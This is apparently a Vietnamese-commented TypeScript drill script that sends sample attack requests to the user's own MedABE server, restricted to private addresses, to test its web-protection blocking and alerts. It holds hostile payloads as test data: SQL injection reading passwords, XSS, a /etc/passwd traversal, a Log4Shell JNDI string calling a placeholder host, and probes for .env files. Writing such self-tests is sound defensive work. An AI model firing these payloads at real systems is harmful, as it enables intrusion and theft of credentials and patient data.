// DIỄN TẬP: gửi vài yêu cầu tấn công mẫu vào CHÍNH máy chủ MedABE của bạn để kiểm tra agent phát hiện, chặn và báo động.
//   npm run thu:tancong                        (trên máy chủ: bị chặn từng yêu cầu + cảnh báo khẩn; KHÔNG bị khoá vì máy chủ không tự khoá mình)
//   npm run thu:tancong -- 192.168.1.50        (chạy từ MÁY KHÁC trong mạng, cần tệp CA: sẽ thấy cả việc bị KHOÁ IP; mở khoá ở tab "Bảo vệ web")
// CHỈ nhận localhost hoặc địa chỉ mạng nội bộ: đây là công cụ tự kiểm tra, không dùng cho hệ thống của người khác.
// Biến tuỳ chọn: RESEARCH_DATA_DIR hoặc CA_FILE (tệp ca.pem), RESEARCH_PORT (8443), RESEARCH_WEB_HTTPS_PORT (5443).
import { existsSync, readFileSync } from 'node:fs';
import { request } from 'node:https';
import { join, resolve } from 'node:path';

const host = process.argv[2] ?? 'localhost';
if (!(host === 'localhost' || /^(127|10)\.\d+\.\d+\.\d+$|^192\.168\.\d+\.\d+$|^172\.(1[6-9]|2\d|3[01])\.\d+\.\d+$/.test(host))) {
  console.error('Chỉ diễn tập vào localhost hoặc địa chỉ mạng nội bộ (10.x, 172.16-31.x, 192.168.x).');
  process.exit(2);
}
const caFile = process.env.CA_FILE ?? join(resolve(process.env.RESEARCH_DATA_DIR ?? 'data-research'), 'tls', 'ca.pem');
if (!existsSync(caFile)) { console.error(`Không thấy tệp CA ${caFile}. Chạy máy chủ một lần, hoặc đặt biến CA_FILE.`); process.exit(2); }
const ca = readFileSync(caFile, 'utf8');
const api = Number(process.env.RESEARCH_PORT ?? 8443), web = Number(process.env.RESEARCH_WEB_HTTPS_PORT ?? 5443);

// request() gửi đường dẫn nguyên văn (fetch sẽ tự gộp "../").
const send = (port: number, path: string, headers: Record<string, string> = {}) => new Promise<string>((done) => {
  const req = request({ host, port, path, headers, ca, timeout: 8000 }, (res) => {
    let body = '';
    res.on('data', (c) => (body += c));
    res.on('end', () => done(`${res.statusCode} ${/"error":"([A-Z_]+)"/.exec(body)?.[1] ?? ''}`.trim()));
  });
  req.on('timeout', () => req.destroy(new Error('quá thời gian')));
  req.on('error', (e) => done(`không kết nối được (${e.message})`));
  req.end();
});

const cases: [string, number, string, Record<string, string>?][] = [
  ['Yêu cầu bình thường (phải qua)', api, '/api/config'],
  ['Chèn SQL', api, '/api/records?patientIdx=1%27%20UNION%20SELECT%20password%20FROM%20users--'],
  ['Chèn script (XSS)', api, '/api/records?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E'],
  ['Đọc tệp hệ thống', api, '/api/records?tep=..%2F..%2F..%2Fetc%2Fpasswd'],
  ['Log4Shell', api, '/api/config', { 'x-api-version': '${jndi:ldap://vi-du.invalid/a}' }],
  ['Công cụ quét sqlmap', api, '/api/config', { 'user-agent': 'sqlmap/1.8' }],
  ['Dò tệp bí mật (giao diện web)', web, '/.env'],
  ['Dò trang WordPress (giao diện web)', web, '/wp-login.php'],
];

console.log(`Diễn tập vào ${host} (API ${api}, giao diện ${web}) — chỉ gửi yêu cầu đọc, không đổi dữ liệu.\n`);
for (const [name, port, path, headers] of cases) console.log(`  ${name.padEnd(38)} → ${await send(port, path, headers)}`);
console.log('\n403 REQUEST_BLOCKED = bị chặn; 403 IP_BLOCKED = địa chỉ đang bị khoá. Xem tab Quản trị → Bảo vệ web và tệp canh-bao.log trong thư mục dữ liệu.');
